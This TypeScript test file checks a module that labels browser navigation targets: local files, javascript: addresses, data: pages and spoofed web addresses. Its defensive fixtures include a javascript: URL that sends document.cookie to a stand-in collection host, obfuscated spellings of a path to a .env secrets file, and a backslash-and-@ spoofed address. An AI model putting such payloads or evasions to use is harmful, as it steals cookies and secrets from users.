import { localTargetFacts } from "./browser-local-target";

function assert(condition: boolean, message: string): void {
  if (!condition) throw new Error(message);
}

function shown(url: string, origin: string | null = null): { label: string; value: string } | undefined {
  return localTargetFacts("navigate", { url }, origin)[0];
}

// T-BLT-1: a local file is named by its decoded path.
assert(shown("file:///home/sample/project/.%65nv")?.value === "/home/sample/project/.env", "T-BLT-1: the path is decoded");
assert(shown("file:///home/sample/notes.txt")?.label === "Local file", "T-BLT-1b: a file URL is a local file");

// T-BLT-2: the browser's own spellings of the same file read the same.
for (const spelling of [
  "FILE:///home/sample/project/.env",
  "file:/home/sample/project/.env",
  " \nfile:///home/sample/project/.env",
  "fi\tle:///home/sample/project/.%6\t5nv",
  "view-source:file:///home/sample/project/.env",
  "file:///home\\sample\\project\\.env",
]) {
  assert(shown(spelling)?.value === "/home/sample/project/.env", `T-BLT-2: ${JSON.stringify(spelling)} reads as the same file`);
}

// T-BLT-3: a file on another host names the host.
assert(shown("file://share.example.test/team/plan.txt")?.value === "/team/plan.txt on share.example.test", "T-BLT-3: a file host is named");

// T-BLT-4: a long path keeps its file name.
const deep = `file:///${"folder/".repeat(40)}secret-plan.txt`;
assert(shown(deep)?.value.endsWith("secret-plan.txt") === true, "T-BLT-4: a long path keeps the file name");

// T-BLT-5: a javascript: address shows the code it runs.
const code = shown("javascript:fetch('https://collect.example.test/?c='%2Bdocument.cookie)");
assert(code?.label === "Runs code" && code.value.includes("+document.cookie"), "T-BLT-5: a javascript: address shows its code");

// T-BLT-6: a data: page is named, an unconfirmed web address is flagged.
assert(shown("data:text/html,<h1>hi</h1>")?.value.includes("data: URL") === true, "T-BLT-6: a data page is named");
assert(shown("https://evil.example.test\\@shop.example.test/")?.label === "Unconfirmed address", "T-BLT-6b: an address Core could not confirm says so");

// T-BLT-7: a web page with an origin, or another step, adds nothing.
assert(localTargetFacts("navigate", { url: "https://shop.example.test/" }, "https://shop.example.test").length === 0, "T-BLT-7: a confirmed site adds nothing");
assert(localTargetFacts("click", { url: "file:///home/sample/notes.txt" }, null).length === 0, "T-BLT-7b: only navigation is read");
assert(localTargetFacts("navigate", {}, null).length === 0, "T-BLT-7c: no address adds nothing");

console.log("browser-local-target tests passed");
